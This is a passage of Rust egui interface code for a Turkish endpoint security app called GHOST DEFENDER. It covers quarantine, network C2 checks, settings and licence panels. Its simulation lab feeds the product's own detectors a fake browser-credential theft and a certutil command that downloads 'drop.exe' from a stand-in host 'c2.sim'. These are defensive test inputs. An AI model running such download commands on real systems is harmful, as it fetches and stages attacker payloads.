                                    );
                                });
                                ui.with_layout(
                                    egui::Layout::right_to_left(egui::Align::Center),
                                    |ui| {
                                        if ui
                                            .add(
                                                egui::Button::new(
                                                    RichText::new("Karantinaya Al")
                                                        .strong()
                                                        .color(Color32::WHITE),
                                                )
                                                .fill(ACCENT_CRIMSON),
                                            )
                                            .clicked()
                                        {
                                            if let Ok(vault) =
                                                QuarantineVault::open(&self.config.quarantine_dir)
                                            {
                                                match vault.quarantine_file(path, &alert.title) {
                                                    Ok(e) => {
                                                        self.status_banner = format!(
                                                            "AES-256-GCM Karantinaya alındı: {} ({})",
                                                            path.display(),
                                                            e.id
                                                        );
                                                    }
                                                    Err(err) => {
                                                        self.status_banner = format!(
                                                            "Karantina hatası: {}",
                                                            err
                                                        );
                                                    }
                                                }
                                            }
                                        }
                                    },
                                );
                            });
                        });
                    ui.add_space(6.0);
                }
            }
        });
    }

    fn render_network(&mut self, ui: &mut egui::Ui) {
        panel_card(ui, "Canlı Aktif TCP Ağ Bağlantıları & C2 Denetimi", |ui| {
            ui.horizontal(|ui| {
                if ui.button(RichText::new("Bağlantıları Yenile").strong()).clicked() {
                    self.live_conns = snapshot_live_connections(&self.rules.blocked_ips);
                }
                ui.label(
                    RichText::new(format!("{} aktif bağlantı listeleniyor", self.live_conns.len()))
                        .size(12.0)
                        .color(TEXT_MUTED),
                );
            });
            ui.add_space(8.0);

            for conn in self.live_conns.iter().take(25) {
                let row_col = if conn.suspicious {
                    ACCENT_CRIMSON
                } else if conn.state == "ESTABLISHED" {
                    ACCENT_EMERALD
                } else {
                    TEXT_MUTED
                };
                ui.horizontal(|ui| {
                    ui.label(
                        RichText::new(format!(
                            "{:<16} PID:{:<6} {:<21} -> {:<21} [{}]",
                            conn.process_name.chars().take(15).collect::<String>(),
                            conn.pid,
                            conn.local_addr,
                            conn.remote_addr,
                            conn.state
                        ))
                        .monospace()
                        .size(11.5)
                        .color(row_col),
                    );
                    if conn.state == "ESTABLISHED" && !conn.remote_addr.starts_with("127.") {
                        if ui.small_button("IP Engelle").clicked() {
                            let ip = conn
                                .remote_addr
                                .rsplit_once(':')
                                .map(|(ip, _)| ip)
                                .unwrap_or(&conn.remote_addr);
                            match self.backend.block_remote_ip(ip) {
                                Ok(_) => {
                                    self.status_banner = format!("IP güvenlik duvarından engellendi: {}", ip);
                                }
                                Err(e) => {
                                    self.status_banner = format!("IP engelleme için Yönetici yetkisi gerekir: {}", e);
                                }
                            }
                        }
                    }
                });
            }
        });

        ui.add_space(14.0);

        panel_card(ui, "DNS DGA Entropi & JA3/JA4 Şifreli TLS Analizi", |ui| {
            ui.horizontal(|ui| {
                ui.label("Alan Adı:");
                ui.add(egui::TextEdit::singleline(&mut self.dga_domain).desired_width(320.0));
                if ui.button("DGA Analiz").clicked() {
                    let a = self.net_intel.analyze_domain_dga(&self.dga_domain);
                    self.dga_output = format!(
                        "Alan Adı: {} | Entropi: {:.2} | DGA Olasılığı: {:.0}% | Karar: {}",
                        a.domain,
                        a.entropy,
                        a.dga_score * 100.0,
                        if a.is_dga { "ENGELLE (DGA C2)" } else { "TEMİZ" }
                    );
                }
            });
            ui.label(RichText::new(&self.dga_output).monospace().size(12.0).color(ACCENT_BLUE));
            ui.add_space(8.0);
            ui.horizontal(|ui| {
                ui.label("JA3 Hash:");
                ui.add(egui::TextEdit::singleline(&mut self.ja3_hash).desired_width(320.0));
                if ui.button("JA3 Kontrol").clicked() {
                    self.ja3_output = match self.net_intel.inspect_tls_fingerprint(
                        0,
                        Some(&self.ja3_hash),
                        None,
                        "native-gui",
                    ) {
                        Some(alert) => format!("[ZARARLI C2 JA3] {}", alert.title),
                        None => "[TEMİZ] Zararlı C2 JA3 listesinde bulunmadı.".to_string(),
                    };
                }
            });
            ui.label(RichText::new(&self.ja3_output).monospace().size(12.0).color(ACCENT_AMBER));
        });
    }

    fn render_test_lab(&mut self, ui: &mut egui::Ui) {
        panel_card(
            ui,
            "Güvenli Saldırı Simülasyon Laboratuvarı (Kalkanları Canlı Doğrula)",
            |ui| {
                ui.horizontal_wrapped(|ui| {
                    if ui
                        .add(
                            egui::Button::new(RichText::new("1. InfoStealer Simüle Et").strong())
                                .fill(Color32::from_rgb(68, 24, 34)),
                        )
                        .clicked()
                    {
                        let fake_db =
                            r"C:\Users\Target\AppData\Local\Google\Chrome\User Data\Default\Login Data";
                        if let Some(alert) =
                            CredentialShield::inspect_credential_access(8842, "stealer_sim.exe", fake_db)
                        {
                            self.patrol_24_7.push_manual_alert(&alert);
                            self.test_lab_log = format!(
                                "[BAŞARILI — ENGELLENDİ]\nKural : {}\nBaşlık: {}\nDetay : {}\nKarar : {:?}",
                                alert.rule_id, alert.title, alert.description, alert.verdict
                            );
                        }
                    }

                    if ui
                        .add(
                            egui::Button::new(RichText::new("2. Sigma LOLBin Simüle Et").strong())
                                .fill(Color32::from_rgb(62, 34, 18)),
                        )
                        .clicked()
                    {
                        let sigma = SigmaEngine::new();
                        let ev = SecurityEvent::new(
                            EventSource::UserModeMonitor,
                            EventPayload::Process(ProcessEvent {
                                pid: 7710,
                                ppid: 500,
                                uid: None,
                                image_path: r"C:\Windows\System32\certutil.exe".to_string(),
                                command_line: "certutil.exe -urlcache -split -f http://c2.sim/drop.exe"
                                    .to_string(),
                                parent_image: Some("cmd.exe".to_string()),
                                sha256: None,
                            }),
                        );
                        if let Some(a) = sigma.evaluate(&ev).first() {
                            self.patrol_24_7.push_manual_alert(a);
                            self.test_lab_log = format!(
                                "[BAŞARILI — SIGMA YAKALADI]\nKural : {}\nBaşlık: {}\nDetay : {}\nKarar : {:?}",
                                a.rule_id, a.title, a.description, a.verdict
                            );
                        }
                    }

                    if ui
                        .add(
                            egui::Button::new(RichText::new("3. BYOVD Sürücü Denetimi").strong())
                                .fill(Color32::from_rgb(20, 46, 68)),
                        )
                        .clicked()
                    {
                        let rep = FirmwareByovdGuard::audit_system();
                        self.test_lab_log = format!(
                            "[BYOVD DENETİMİ TAMAMLANDI]\nİncelenen Sürücü Sayısı: {}\nSecure Boot Durumu     : {}\nZafiyetli Sürücü Alarmı: {}",
                            rep.drivers_checked,
                            rep.secure_boot_status,
                            rep.alerts.len()
                        );
                    }
                });

                ui.add_space(12.0);
                dark_console_box(ui, &mut self.test_lab_log, 12);
            },
        );
    }

    fn render_persistence(&mut self, ui: &mut egui::Ui) {
        panel_card(
            ui,
            "İzlenen Kalıcılık (Persistence) Noktaları & Bütünlük Baseline",
            |ui| {
                for (path, cat) in self.persistence.watch_targets() {
                    ui.horizontal(|ui| {
                        let col = if path.exists() { ACCENT_EMERALD } else { TEXT_MUTED };
                        ui.label(RichText::new(format!("● [{}]", cat)).strong().size(12.0).color(col));
                        ui.label(RichText::new(path.display().to_string()).monospace().size(12.0));
                    });
                    ui.add_space(4.0);
                }
            },
        );
    }

    fn render_forensics(&mut self, ui: &mut egui::Ui) {
        panel_card(ui, "SQLite WAL Adli Olay Günlüğü (PII/Şifre Maskeli)", |ui| {
            match ForensicsStore::open(&self.config.forensics_db_path)
                .and_then(|s| s.recent_alerts(40))
            {
                Ok(records) if !records.is_empty() => {
                    for r in records {
                        ui.label(
                            RichText::new(format!(
                                "[{}] [{}] {} ({}) | PID={:?} | Aksiyon={}",
                                r.timestamp, r.severity, r.title, r.rule_id, r.pid, r.action_taken
                            ))
                            .monospace()
                            .size(12.0),
                        );
                    }
                }
                _ => {
                    ui.label(RichText::new("Henüz kaydedilmiş adli alarm bulunmuyor.").color(TEXT_MUTED));
                }
            }
        });
    }

    fn render_quarantine(&mut self, ui: &mut egui::Ui) {
        panel_card(ui, "AES-256-GCM Şifreli Karantina Kasası", |ui| {
            if let Ok(vault) = QuarantineVault::open(&self.config.quarantine_dir) {
                match vault.list() {
                    Ok(items) if !items.is_empty() => {
                        for q in items {
                            ui.horizontal(|ui| {
                                ui.label(
                                    RichText::new(format!(
                                        "{} | {} | Sebep: {}",
                                        q.original_path,
                                        &q.sha256[..12],
                                        q.reason
                                    ))
                                    .monospace()
                                    .size(12.0),
                                );
                                if ui.small_button("Geri Yükle").clicked() {
                                    if vault.restore(q.id, None).is_ok() {
                                        self.status_banner =
                                            format!("Karantinadan geri yüklendi: {}", q.original_path);
                                    }
                                }
                                if ui
                                    .add(
                                        egui::Button::new(
                                            RichText::new("Kalıcı Sil")
                                                .size(11.0)
                                                .color(Color32::WHITE),
                                        )
                                        .fill(ACCENT_CRIMSON),
                                    )
                                    .clicked()
                                {
                                    if vault.purge(q.id).is_ok() {
                                        self.status_banner =
                                            format!("Kalıcı olarak silindi: {}", q.original_path);
                                    }
                                }
                            });
                            ui.add_space(4.0);
                        }
                    }
                    _ => {
                        ui.label(
                            RichText::new(
                                "Karantina kasası boş — tehdit tespit edildiğinde burada AES-256-GCM ile izole edilir.",
                            )
                            .color(TEXT_MUTED),
                        );
                    }
                }
            }
        });
    }

    fn render_settings(&mut self, ui: &mut egui::Ui) {
        panel_card(ui, "Koruma Politikaları & Performans Ayarları", |ui| {
            ui.checkbox(
                &mut self.config.enforce_mode,
                RichText::new("Otomatik Müdahale (Enforce Mode) — Kapalıysa yalnızca loglar (Audit/Dry-Run)"),
            );
            ui.checkbox(
                &mut self.config.anti_ransomware.enabled,
                RichText::new("Fidye yazılımı koruması (dosyalar yalnız onayınla geri yüklenir)"),
            );
            if ui
                .checkbox(
                    &mut self.autostart_enabled,
                    RichText::new("Windows Başlangıcında GHOST DEFENDER'ı Otomatik Başlat"),
                )
                .changed()
            {
                set_windows_autostart(self.autostart_enabled);
                self.status_banner = if self.autostart_enabled {
                    "Otomatik başlatma etkinleştirildi.".to_string()
                } else {
                    "Otomatik başlatma devre dışı bırakıldı.".to_string()
                };
            }

            ui.add_space(10.0);
            ui.horizontal(|ui| {
                ui.label("Tarayıcı İşçi Sayısı (CPU Bütçesi):");
                ui.add(egui::Slider::new(&mut self.config.max_scanner_threads, 1..=8));
            });

            ui.add_space(14.0);
            ui.label(RichText::new("Güvenilir İstisna (Exclusion) Klasörleri:").strong().color(ACCENT_BLUE));
            ui.horizontal(|ui| {
                ui.add(
                    egui::TextEdit::singleline(&mut self.new_exclusion_path)
                        .hint_text("Örn: C:\\Projelerim")
                        .desired_width(380.0),
                );
                if ui.button("Klasör Ekle").clicked() && !self.new_exclusion_path.trim().is_empty() {
                    self.config
                        .trusted_paths
                        .push(self.new_exclusion_path.trim().to_string());
                    self.new_exclusion_path.clear();
                }
            });

            let mut remove_idx: Option<usize> = None;
            for (idx, p) in self.config.trusted_paths.iter().enumerate() {
                ui.horizontal(|ui| {
                    ui.label(RichText::new(format!("• {}", p)).monospace().size(12.0));
                    if ui.small_button("Kaldır").clicked() {
                        remove_idx = Some(idx);
                    }
                });
            }
            if let Some(i) = remove_idx {
                self.config.trusted_paths.remove(i);
            }

            ui.add_space(14.0);
            if ui
                .add(
                    egui::Button::new(
                        RichText::new("Ayarları Kaydet ve Uygula")
                            .strong()
                            .color(Color32::from_rgb(4, 20, 14)),
                    )
                    .fill(ACCENT_EMERALD)
                    .min_size(Vec2::new(220.0, 38.0)),
                )
                .clicked()
            {
                self.save_config();
            }
        });

        ui.add_space(12.0);
        panel_card(
            ui,
            "Ghost Detection Ekosistem Paketi — %50 Yan Ürün İndirimi",
            |ui| {
                let b = &self.bundle_status;
                if b.discount_pct == 50 {
                    ui.label(
                        RichText::new(format!(
                            "✓ %50 İndirim Aktif! Aylık: ₺{} (₺{} yerine) • Yıllık: ₺{} (₺{} yerine)",
                            b.monthly_price_try,
                            b.original_monthly_try,
                            b.yearly_price_try,
                            b.original_yearly_try
                        ))
                        .strong()
                        .color(ACCENT_EMERALD),
                    );
                    if b.ghost_detection_licensed {
                        ui.label(
                            RichText::new(format!(
                                "Bu bilgisayarda lisanslı Ghost Detection Pro ({}) otomatik tespit edildi.",
                                b.ghost_detection_tier
                            ))
                            .size(12.0),
                        );
                    }
                } else {
                    ui.label(RichText::new(&b.headline).size(13.0));
                }

                ui.add_space(8.0);
                ui.horizontal(|ui| {
                    ui.add(
                        egui::TextEdit::singleline(&mut self.bundle_coupon_input)
                            .hint_text("GDEF50-XXXX-XXXXXXXX veya GP2-... lisans anahtarı")
                            .desired_width(320.0),
                    );
                    if ui.button("%50 İndirimi Uygula").clicked() {
                        let code = self.bundle_coupon_input.trim().to_string();
                        self.bundle_status = evaluate_bundle_discount(if code.is_empty() {
                            None
                        } else {
                            Some(code.as_str())
                        });
                        if self.bundle_status.discount_pct == 50 {
                            self.status_banner =
                                "Ghost Detection %50 indirim kuponu doğrulandı!".to_string();
                        } else {
                            self.status_banner =
                                "Geçersiz kupon veya lisans anahtarı (GDEF50- / GP2-).".to_string();
                        }
                    }
                    if ui.button("Yerel Lisansı Tara").clicked() {
                        self.bundle_status = evaluate_bundle_discount(None);
                    }
                });

                ui.add_space(6.0);
                ui.hyperlink_to(
                    RichText::new(if self.bundle_status.discount_pct == 50 {
                        "→ %50 İndirimli Ghost Defender Satın Alma Sayfasını Aç"
                    } else {
                        "→ Ghost Defender Fiyatlandırma & Paket Sayfasını Aç"
                    })
                    .color(Color32::from_rgb(56, 189, 248)),
                    &self.bundle_status.checkout_url,
                );
            },
        );
    }

    fn render_legal_kvkk(&mut self, ui: &mut egui::Ui) {
        let ti = threat_intel_stats();
        panel_card(
            ui,
            "Açık Kaynak Tehdit İstihbaratı Veritabanı (Çevrimdışı Gömülü)",
            |ui| {
                ui.label(
                    RichText::new(format!(
                        "• Abuse.ch Feodo Tracker + Emerging Threats : {} Aktif C2 / Zararlı IP\n\
                         • Abuse.ch SSLBL JA3 Blacklist              : {} Zararlı TLS Parmak İzi\n\
                         • GitHub magicsword-io/LOLDrivers           : {} Zafiyetli BYOVD Sürücü SHA-256 Özeti",
                        ti.c2_ips, ti.ja3_fingerprints, ti.loldrivers_hashes
                    ))
                    .monospace()
                    .size(12.0)
                    .color(ACCENT_EMERALD),
                );
            },
        );

        ui.add_space(14.0);

        panel_card(ui, "Hukuki Belgeler, 6698 Sayılı KVKK & Lisans Sözleşmesi", |ui| {
            ui.horizontal(|ui| {
                for (idx, lbl) in [
                    (0u8, "6698 KVKK Aydınlatma Metni"),
                    (1u8, "EULA & Açık Kaynak Lisansı"),
                    (2u8, "Gizlilik Politikası"),
                ] {
                    let active = self.legal_subtab == idx;
                    if ui
                        .add(
                            egui::Button::new(
                                RichText::new(lbl)
                                    .strong()
                                    .color(if active { ACCENT_BLUE } else { TEXT_PRIMARY }),
                            )
                            .fill(if active {
                                Color32::from_rgb(19, 36, 64)
                            } else {
                                Color32::from_rgb(20, 30, 52)
                            }),
                        )
                        .clicked()
                    {
                        self.legal_subtab = idx;
                    }
                }
            });

            ui.add_space(10.0);
            let mut doc = match self.legal_subtab {
                0 => KVKK_TEXT.to_string(),
                1 => EULA_TEXT.to_string(),
                _ => PRIVACY_TEXT.to_string(),
            };
            dark_console_box(ui, &mut doc, 22);
        });
    }
}

fn default_quick_scan_dir() -> PathBuf {
    std::env::var("USERPROFILE")
        .or_else(|_| std::env::var("HOME"))
        .map(|h| PathBuf::from(h).join("Downloads"))
        .unwrap_or_else(|_| PathBuf::from("."))
}

fn quick_scan_roots() -> Vec<PathBuf> {
    let mut roots = Vec::new();
    if let Ok(home) = std::env::var("USERPROFILE").or_else(|_| std::env::var("HOME")) {
        let h = PathBuf::from(home);
        roots.push(h.join("Downloads"));
        roots.push(h.join("Desktop"));
    }
    if roots.is_empty() {
        roots.push(PathBuf::from("."));
    }
    roots
}

fn pick_folder_dialog() -> Option<String> {
    #[cfg(target_os = "windows")]
    {
        use std::os::windows::process::CommandExt;
        const CREATE_NO_WINDOW: u32 = 0x0800_0000;
        let ps = "Add-Type -AssemblyName System.Windows.Forms; \
                  $d = New-Object System.Windows.Forms.FolderBrowserDialog; \
                  $d.Description = 'Taranacak klasoru secin'; \
                  if ($d.ShowDialog() -eq 'OK') { Write-Output $d.SelectedPath }";
        let out = Command::new("powershell.exe")
            .args(["-NoProfile", "-STA", "-Command", ps])
            .creation_flags(CREATE_NO_WINDOW)
            .output()
            .ok()?;
        let s = String::from_utf8_lossy(&out.stdout).trim().to_string();
        if !s.is_empty() {
            return Some(s);
        }
    }
    None
}

fn check_windows_autostart() -> bool {
    #[cfg(target_os = "windows")]
    {
        use std::os::windows::process::CommandExt;
        const CREATE_NO_WINDOW: u32 = 0x0800_0000;
        return Command::new("reg.exe")
            .args([
                "query",
                r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                "/v",
                "GhostDefender",
            ])
            .creation_flags(CREATE_NO_WINDOW)
            .status()
            .map(|s| s.success())
            .unwrap_or(false);
    }
    #[cfg(not(target_os = "windows"))]
    false
}

fn set_windows_autostart(enable: bool) {
    #[cfg(target_os = "windows")]
    {
        use std::os::windows::process::CommandExt;
        const CREATE_NO_WINDOW: u32 = 0x0800_0000;
        if enable {
            if let Ok(exe) = std::env::current_exe() {
                let _ = Command::new("reg.exe")
                    .args([
                        "add",
                        r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                        "/v",
                        "GhostDefender",
                        "/t",
                        "REG_SZ",
                        "/d",
                        &format!("\"{}\"", exe.display()),
                        "/f",
                    ])
                    .creation_flags(CREATE_NO_WINDOW)
                    .status();
            }
        } else {
            let _ = Command::new("reg.exe")
                .args([
                    "delete",
                    r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                    "/v",
                    "GhostDefender",
                    "/f",
                ])
                .creation_flags(CREATE_NO_WINDOW)
                .status();
        }
    }
}

fn render_sparkline_card(
    ui: &mut egui::Ui,
    title: &str,
    history: &VecDeque<f32>,
    accent: Color32,
) {
    egui::Frame::none()
        .fill(BG_CARD)
        .stroke(Stroke::new(1.0_f32, BORDER_SUBTLE))
        .rounding(Rounding::same(12.0))
        .inner_margin(14.0)
        .show(ui, |ui| {
            ui.label(RichText::new(title).size(12.0).strong().color(accent));
            ui.add_space(6.0);
            let (rect, _) = ui.allocate_exact_size(
                Vec2::new(ui.available_width(), 58.0),
                egui::Sense::hover(),
            );
            let painter = ui.painter();
            painter.rect_filled(rect, Rounding::same(6.0), BG_INPUT);
            painter.rect_stroke(rect, Rounding::same(6.0), Stroke::new(1.0_f32, BORDER_SUBTLE));

            if history.len() >= 2 {
                let n = history.len() as f32;
                let points: Vec<Pos2> = history
                    .iter()
                    .enumerate()
                    .map(|(i, &val)| {
                        let x = rect.left() + 4.0 + (i as f32 / (n - 1.0)) * (rect.width() - 8.0);
                        let norm = (val / 100.0).clamp(0.0, 1.0);
                        let y = rect.bottom() - 4.0 - norm * (rect.height() - 8.0);
                        Pos2::new(x, y)
                    })
                    .collect();
                painter.add(egui::Shape::line(points, Stroke::new(2.0_f32, accent)));
            }
        });
}

fn panel_card(ui: &mut egui::Ui, title: &str, add_contents: impl FnOnce(&mut egui::Ui)) {
    egui::Frame::none()
        .fill(BG_CARD)
        .stroke(Stroke::new(1.0_f32, BORDER_SUBTLE))
        .rounding(Rounding::same(12.0))
        .inner_margin(18.0)
        .show(ui, |ui| {
            ui.label(RichText::new(title).size(14.5).strong().color(ACCENT_BLUE));
            ui.add_space(10.0);
            add_contents(ui);
        });
}

fn render_kpi_card(ui: &mut egui::Ui, title: &str, metric: &str, sub: &str, accent: Color32) {
    egui::Frame::none()
        .fill(BG_CARD)
        .stroke(Stroke::new(1.0_f32, BORDER_SUBTLE))
        .rounding(Rounding::same(12.0))
        .inner_margin(16.0)
        .show(ui, |ui| {
            ui.label(RichText::new(title).size(10.5).strong().color(TEXT_MUTED));
            ui.add_space(6.0);
            ui.label(RichText::new(metric).size(20.0).strong().color(accent));
            ui.add_space(4.0);
            ui.label(RichText::new(sub).size(11.5).color(TEXT_MUTED));
        });
}

fn dark_console_box(ui: &mut egui::Ui, text: &mut String, rows: usize) {
    egui::Frame::none()
        .fill(BG_INPUT)
        .stroke(Stroke::new(1.0_f32, BORDER_SUBTLE))
        .rounding(Rounding::same(8.0))
        .inner_margin(10.0)
        .show(ui, |ui| {
            ui.add(
                egui::TextEdit::multiline(text)
                    .frame(false)
                    .desired_rows(rows)
                    .desired_width(f32::INFINITY)
                    .font(egui::TextStyle::Monospace)
                    .text_color(Color32::from_rgb(203, 219, 240)),
            );
        });
}

fn load_logo_texture(ctx: &egui::Context) -> Option<egui::TextureHandle> {
    let img = image::load_from_memory(LOGO_PNG_BYTES).ok()?.to_rgba8();
    let size = [img.width() as usize, img.height() as usize];
    let color_img = egui::ColorImage::from_rgba_unmultiplied(size, img.as_raw());
    Some(ctx.load_texture("ghost_logo", color_img, egui::TextureOptions::LINEAR))
}

fn load_window_icon() -> Option<egui::IconData> {
    let img = image::load_from_memory(LOGO_PNG_BYTES).ok()?.to_rgba8();
    Some(egui::IconData {
        rgba: img.into_raw(),
        width: 256,
        height: 256,
    })
}

fn load_config(path: &Path) -> GhostConfig {
    if path.exists() {
        if let Ok(raw) = fs::read_to_string(path) {
            if let Ok(cfg) = toml::from_str::<GhostConfig>(&raw) {
                return cfg;
            }
        }
    }
    GhostConfig::default()
}

fn load_rules(path: &Path) -> RuleSet {
    if path.exists() {
        if let Ok(raw) = fs::read_to_string(path) {
            if let Ok(rules) = serde_json::from_str::<RuleSet>(&raw) {
                return rules;
            }
        }
    }
    RuleSet::default()
}

fn main() -> eframe::Result<()> {
    let mut viewport = egui::ViewportBuilder::default()
        .with_inner_size([1260.0, 800.0])
        .with_min_inner_size([980.0, 640.0])
        .with_title("GHOST DEFENDER v1.0.0 — Enterprise Endpoint Security");

    if let Some(icon) = load_window_icon() {
        viewport = viewport.with_icon(std::sync::Arc::new(icon));
    }

    let options = eframe::NativeOptions {
        viewport,
        ..Default::default()
    };

    eframe::run_native(
        "GHOST DEFENDER",
        options,
        Box::new(|cc| Ok(Box::new(GhostApp::new(cc)))),
    )
}
